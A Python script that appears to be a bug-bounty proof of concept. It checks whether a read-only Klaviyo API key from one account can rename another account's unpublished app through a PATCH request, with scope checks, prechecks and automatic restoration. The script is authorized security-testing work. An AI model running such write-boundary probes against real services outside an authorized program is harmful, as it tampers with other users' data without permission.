#!/usr/bin/env python3
"""One bounded B-read-key attempt to rename A's own unpublished app."""
from __future__ import annotations

import argparse
import getpass
import json
import re
import urllib.error
import urllib.request

from bbintel.scope import require_authorized_execution

BASE = "https://a.klaviyo.com/api"
REVISION = "2026-10-15.pre"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


def request(opener, path: str, key: str, *, method: str = "GET", body: bytes | None = None):
    require_authorized_execution("bugcrowd", "klaviyo-og", BASE, path=path)
    req = urllib.request.Request(
        BASE + path,
        method=method,
        data=body,
        headers={
            "Authorization": "Klaviyo-API-Key " + key,
            "Accept": "application/vnd.api+json",
            "Content-Type": "application/vnd.api+json",
            "revision": REVISION,
            "User-Agent": "BB-Hunter-Workspace/1.0",
        },
    )
    try:
        with opener.open(req, timeout=12) as response:
            return response.status, response.read(65536)
    except urllib.error.HTTPError as error:
        return error.code, b""


def app_from_body(body: bytes):
    try:
        data = json.loads(body)["data"]
        attrs = data["attributes"]
        return data.get("id"), attrs.get("name", attrs.get("title")), attrs.get("status")
    except (ValueError, KeyError, TypeError):
        return None, None, None


def patch_title(opener, key: str, app_id: str, title: str):
    payload = {"data": {"type": "application", "id": app_id, "attributes": {"title": title}}}
    body = json.dumps(payload, separators=(",", ":")).encode()
    return request(opener, "/applications/" + app_id, key, method="PATCH", body=body)


def main():
    require_authorized_execution("bugcrowd", "klaviyo-og", BASE, path="/api/accounts" if not BASE.endswith("/api") else "/accounts")
    parser = argparse.ArgumentParser()
    parser.add_argument("--application-id", required=True)
    parser.add_argument("--own-account-id", required=True)
    parser.add_argument("--original-title", required=True)
    parser.add_argument("--probe-title", required=True)
    args = parser.parse_args()
    if not re.fullmatch(r"[A-Za-z0-9_-]{6,80}", args.application_id) or not re.fullmatch(r"[A-Za-z0-9]{6}", args.own_account_id):
        parser.error("Invalid owned fixture identifiers")
    if args.original_title == args.probe_title:
        parser.error("Probe title must differ from original")
    print("Klaviyo write-boundary helper is running. No key has been requested yet.")
    print("It will make one PATCH of A's own unpublished app, then verify and restore if needed.")
    if input("Type READY and press Enter to enable hidden key input: ").strip() != "READY":
        raise SystemExit("Cancelled; no requests sent")
    key = getpass.getpass("B Accounts+Applications Read key (hidden): ")
    if not re.fullmatch(r"pk_[A-Za-z0-9_-]{20,}", key):
        raise SystemExit("Invalid key format; no requests sent")
    opener = urllib.request.build_opener(NoRedirect)
    status, body = request(opener, "/accounts", key)
    if status != 200:
        raise SystemExit(f"B baseline HTTP {status}; stopped")
    try:
        ids = [item["id"] for item in json.loads(body)["data"]]
    except (ValueError, KeyError, TypeError):
        raise SystemExit("Unexpected baseline shape; stopped")
    if ids != [args.own_account_id]:
        raise SystemExit("Key is not from B account; stopped")
    print("B baseline: HTTP 200, expected own account")
    status, body = request(opener, "/applications/" + args.application_id, key)
    response_id, title, app_status = app_from_body(body)
    if status != 200 or response_id != args.application_id:
        raise SystemExit(f"A fixture precheck HTTP {status}, expected resource ID not confirmed; stopped")
    print("A fixture precheck: HTTP 200, expected resource ID")
    print("B-visible title matches A UI:", title == args.original_title)
    print("B-visible status:", app_status if app_status in ("draft", "unpublished", "submitted_for_review", "published") else "other-or-null")
    if (title is not None and title != args.original_title) or app_status in ("submitted_for_review", "published"):
        raise SystemExit("A fixture changed or locked; stopped before PATCH")
    status, _ = patch_title(opener, key, args.application_id, args.probe_title)
    print("B read-only key PATCH A app: HTTP", status)
    check_status, check_body = request(opener, "/applications/" + args.application_id, key)
    _, check_title, _ = app_from_body(check_body)
    print("Post-PATCH read: HTTP", check_status)
    print("A title changed:", check_title == args.probe_title)
    if 200 <= status < 300 or check_title == args.probe_title:
        restore_status, _ = patch_title(opener, key, args.application_id, args.original_title)
        print("Restore PATCH: HTTP", restore_status)
        final_status, final_body = request(opener, "/applications/" + args.application_id, key)
        _, final_title, _ = app_from_body(final_body)
        print("Final original title restored:", final_status == 200 and final_title == args.original_title)
    elif check_status != 200:
        print("Owner UI verification needed: post-PATCH state unavailable")


if __name__ == "__main__":
    main()
